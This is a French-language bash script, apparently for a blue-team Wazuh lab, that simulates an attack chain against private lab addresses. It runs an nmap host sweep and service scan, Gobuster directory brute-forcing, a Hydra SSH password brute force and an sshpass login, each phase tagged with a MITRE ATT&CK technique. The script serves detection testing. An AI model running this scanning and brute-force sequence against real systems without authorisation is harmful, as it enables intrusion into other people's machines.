#!/bin/bash

# ==============================================================================
# Script de simulation d'attaque pour Labo Blue Team / Wazuh
# Objectif : Générer des artefacts et des journaux détectables par le SIEM
# Auteur : Assana3
# ==============================================================================

# Fonction pour horodater chaque action
log_action() {
    echo "============================================================"
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] PHASE : $1"
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] MITRE ATT&CK : $2"
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] ACTION : $3"
    echo "============================================================"
}

# --- CONFIGURATION ---
TARGET_SUBNET="172.30.20.0/24"
TARGET_WEB_IP="172.30.20.10"
TARGET_SSH_IP="172.30.20.11"
WORDLIST="/tmp/web_paths.txt"
PASS_LIST="/tmp/pass.txt"

# Création des wordlists
echo -e "admin\nlogin\nbackup\n.htaccess\nconfig.php\nsecret\ndashboard\nwp-admin" > "$WORDLIST"
echo -e "123456\npassword\nadmin\nazerty\nwazuh123\npassword123" > "$PASS_LIST"

# ==============================================================================
# PHASE 1 : Découverte (Host Discovery) - T1018
# ==============================================================================
log_action "1. Découverte" "T1018" "Ping sweep sur le sous-réseau cible"
nmap -sn "$TARGET_SUBNET"
sleep 2

# ==============================================================================
# PHASE 2 : Énumération (Port & Version Scanning) - T1046
# ==============================================================================
log_action "2. Énumération" "T1046" "Scan Nmap des ports et versions sur les cibles"
nmap -sV -p 80,443,8080 "$TARGET_WEB_IP"
nmap -sV -p 22 "$TARGET_SSH_IP"
sleep 2

# ==============================================================================
# PHASE 3 : Reconnaissance Web (Directory Bruteforcing) - T1595.003
# ==============================================================================
log_action "3. Reconnaissance Web" "T1595.003" "Recherche de répertoires/fichiers cachés avec Gobuster"
gobuster dir -u "http://$TARGET_WEB_IP" -w "$WORDLIST" -t 5 -q
sleep 2

# ==============================================================================
# PHASE 4 : Brute Force SSH - T1110.001
# ==============================================================================
log_action "4. Brute Force SSH" "T1110.001" "Tentative de devinette de mot de passe avec Hydra"
hydra -l weakuser -P "$PASS_LIST" ssh://"$TARGET_SSH_IP" -t 4 -V
sleep 2

# ==============================================================================
# PHASE 5 : Accès Initial (Valid Accounts) - T1078
# ==============================================================================
log_action "5. Accès Initial" "T1078" "Connexion SSH réussie et exécution de commandes"
sshpass -p 'password123' ssh -o StrictHostKeyChecking=no weakuser@"$TARGET_SSH_IP" 'echo "=== SESSION ÉTABLIE ==="; whoami; hostname; date; echo "====================="'

echo "============================================================"
echo "[$(date '+%Y-%m-%d %H:%M:%S')] SCÉNARIO D'ATTAQUE TERMINÉ."
echo "============================================================"
